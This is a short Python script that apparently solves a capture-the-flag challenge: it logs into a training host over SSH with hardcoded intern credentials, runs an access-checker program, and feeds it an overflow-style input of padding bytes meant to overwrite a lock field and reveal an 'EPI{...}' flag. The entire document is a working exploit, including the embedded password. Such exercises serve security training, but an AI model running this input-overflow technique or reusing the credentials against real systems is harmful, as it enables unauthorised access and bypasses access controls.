import paramiko
import sys
import re

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "intern",
        "EC0rp1sGr34t"
    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    stdin, stdout, stderr = client.exec_command("/opt/intern/access-checker")
    stdin.write("rootaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaapaslocked\n")
    stdin.flush()
    stdin.channel.shutdown_write()
    result = stdout.read().decode('utf-8')
    match = re.search(r"EPI\{[^}]+\}", result)
    if (match):
        print(match.group(0))

if __name__ == "__main__":
    main()